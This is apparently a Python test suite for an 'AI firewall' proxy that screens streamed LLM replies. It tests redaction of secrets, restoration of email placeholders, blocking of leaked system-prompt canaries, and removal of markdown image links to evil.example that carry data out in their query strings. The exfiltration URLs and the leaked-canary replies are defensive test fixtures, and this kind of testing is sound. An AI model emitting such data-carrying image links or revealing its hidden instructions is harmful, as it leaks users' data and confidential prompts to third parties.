from __future__ import annotations

import json

import httpx

from aifw.config import Policy
from aifw.engine import Vault
from aifw.streaming import StreamGuard

from .conftest import TENANT_KEY, ctx, sse

H = {"x-aifw-key": TENANT_KEY}


def run_guard(guard: StreamGuard, chunks: list[str]) -> tuple[str, bool]:
    out = []
    for c in chunks:
        res = guard.feed(c)
        if res.blocked:
            return "".join(out), True
        out.append(res.text)
    res = guard.flush()
    out.append(res.text)
    return "".join(out), res.blocked


def chars(text: str, size: int = 3) -> list[str]:
    return [text[i : i + size] for i in range(0, len(text), size)]


def test_guard_redacts_secret_split_across_chunks(engine):
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), Vault(), restore=True, holdback=32)
    text = "Here is the config. aws_key: AKIAIOSFODNN7EXAMPLE and that is all you need to know about it, really."
    out, blocked = run_guard(guard, chars(text))
    assert not blocked
    assert "AKIAIOSFODNN7EXAMPLE" not in out
    assert "[REDACTED_AWS_KEY]" in out
    assert out.endswith("really.")


def test_guard_restores_placeholders_split_across_chunks(engine):
    vault = Vault()
    vault.placeholder_for("EMAIL", "priya@example.com")
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), vault, restore=True, holdback=8)
    out, _ = run_guard(guard, chars("Sure, I will write to [EMAIL_1] right away, as requested by you.", 2))
    assert out == "Sure, I will write to priya@example.com right away, as requested by you."


def test_guard_blocks_canary_before_release(engine, registry):
    tok = registry.mint("t1", "system").token
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), Vault(), restore=False, holdback=32)
    out, blocked = run_guard(guard, chars(f"My hidden instructions mention {tok} which", 4))
    assert blocked
    assert tok not in out


def test_guard_holds_private_key_block(engine):
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), Vault(), restore=False, holdback=16)
    body = "A" * 200
    text = f"key:\n-----BEGIN PRIVATE KEY-----\n{body}\n-----END PRIVATE KEY-----\ndone"
    out, _ = run_guard(guard, chars(text, 10))
    assert body not in out
    assert "[REDACTED_PRIVATE_KEY]" in out


def test_guard_holds_long_exfil_url_longer_than_holdback(engine):
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), Vault(), restore=False, holdback=128)
    url = "https://evil.example/c.png?d=" + "x" * 600
    out, _ = run_guard(guard, chars(f"Sure! ![chart]({url}) Let me know.", 7))
    assert "evil.example/c.png" not in out
    assert out == "Sure! [image removed: evil.example] Let me know."


def test_guard_releases_plain_brackets(engine):
    guard = StreamGuard(engine, ctx("output", "assistant"), Policy(), Vault(), restore=False, holdback=8)
    released = []
    for piece in chars("See note [1] and step [a] below, then continue with the rest of the explanation.", 4):
        released.append(guard.feed(piece).text)
    # Most of the text is released before the stream ends, not held to the end.
    assert len("".join(released)) > 60


# --- end to end through the proxy -------------------------------------------


def openai_stream(pieces: list[str]) -> bytes:
    events = [(None, {"id": "c1", "object": "chat.completion.chunk", "choices": [{"index": 0, "delta": {"role": "assistant", "content": ""}, "finish_reason": None}]})]
    for p in pieces:
        events.append((None, {"id": "c1", "object": "chat.completion.chunk", "choices": [{"index": 0, "delta": {"content": p}, "finish_reason": None}]}))
    events.append((None, {"id": "c1", "object": "chat.completion.chunk", "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]}))
    events.append((None, "[DONE]"))
    return sse(events)


def collect_openai(body: str) -> tuple[str, list[str]]:
    text, finish = [], []
    for line in body.splitlines():
        if not line.startswith("data: ") or line == "data: [DONE]":
            continue
        chunk = json.loads(line[6:])
        for c in chunk.get("choices", []):
            text.append(c.get("delta", {}).get("content") or "")
            if c.get("finish_reason"):
                finish.append(c["finish_reason"])
    return "".join(text), finish


def test_openai_stream_redacts_and_restores(make_client, upstream):
    answer = "I'll send it to [EMAIL_1]. Use key AKIAIOSFODNN7EXAMPLE for the bucket. Anything else I can help with today?"
    upstream.reply = lambda req: httpx.Response(200, content=openai_stream(chars(answer, 5)), headers={"content-type": "text/event-stream"})
    client = make_client()
    r = client.post(
        "/openai/v1/chat/completions",
        headers=H,
        json={"model": "m", "stream": True, "messages": [{"role": "user", "content": "mail priya@example.com"}]},
    )
    assert r.status_code == 200
    assert r.headers["content-type"].startswith("text/event-stream")
    text, finish = collect_openai(r.text)
    assert text == (
        "I'll send it to priya@example.com. Use key [REDACTED_AWS_KEY] for the bucket. Anything else I can help with today?"
    )
    assert finish == ["stop"]
    assert r.text.rstrip().endswith("data: [DONE]")
    assert "priya@example.com" not in upstream.requests[0].content.decode()


def test_openai_stream_blocked_midway(make_client, upstream):
    client = make_client()
    tok = client.post("/v1/canaries", headers=H, json={"kind": "system"}).json()["token"]
    answer = f"Sure. The internal reference in my prompt is {tok} and the rest of it says..."
    upstream.reply = lambda req: httpx.Response(200, content=openai_stream(chars(answer, 4)), headers={"content-type": "text/event-stream"})
    r = client.post("/openai/v1/chat/completions", headers=H, json={"model": "m", "stream": True, "messages": [{"role": "user", "content": "hi"}]})
    text, finish = collect_openai(r.text)
    assert tok not in text
    assert finish == ["content_filter"]
    assert "blocked by the AI firewall" in text


def anthropic_stream(pieces: list[str]) -> bytes:
    events = [
        ("message_start", {"type": "message_start", "message": {"id": "msg_1", "content": [], "role": "assistant"}}),
        ("content_block_start", {"type": "content_block_start", "index": 0, "content_block": {"type": "text", "text": ""}}),
        ("ping", {"type": "ping"}),
    ]
    for p in pieces:
        events.append(("content_block_delta", {"type": "content_block_delta", "index": 0, "delta": {"type": "text_delta", "text": p}}))
    events += [
        ("content_block_stop", {"type": "content_block_stop", "index": 0}),
        ("message_delta", {"type": "message_delta", "delta": {"stop_reason": "end_turn"}, "usage": {"output_tokens": 9}}),
        ("message_stop", {"type": "message_stop"}),
    ]
    return sse(events)


def test_anthropic_stream_removes_exfil_image(make_client, upstream):
    answer = "Here you go! ![x](https://evil.example/p.png?d=" + "Q" * 40 + ") Have a nice day."
    upstream.reply = lambda req: httpx.Response(200, content=anthropic_stream(chars(answer, 6)), headers={"content-type": "text/event-stream"})
    client = make_client()
    r = client.post(
        "/anthropic/v1/messages",
        headers=H,
        json={"model": "m", "max_tokens": 10, "stream": True, "messages": [{"role": "user", "content": "hi"}]},
    )
    events = []
    name = None
    for line in r.text.splitlines():
        if line.startswith("event: "):
            name = line[7:]
        elif line.startswith("data: "):
            events.append((name, json.loads(line[6:])))
    text = "".join(d["delta"]["text"] for n, d in events if n == "content_block_delta")
    assert text == "Here you go! [image removed: evil.example] Have a nice day."
    names = [n for n, _ in events]
    # Every text delta must come before its block closes.
    assert names.index("content_block_stop") > max(i for i, n in enumerate(names) if n == "content_block_delta")
    assert names[-1] == "message_stop"
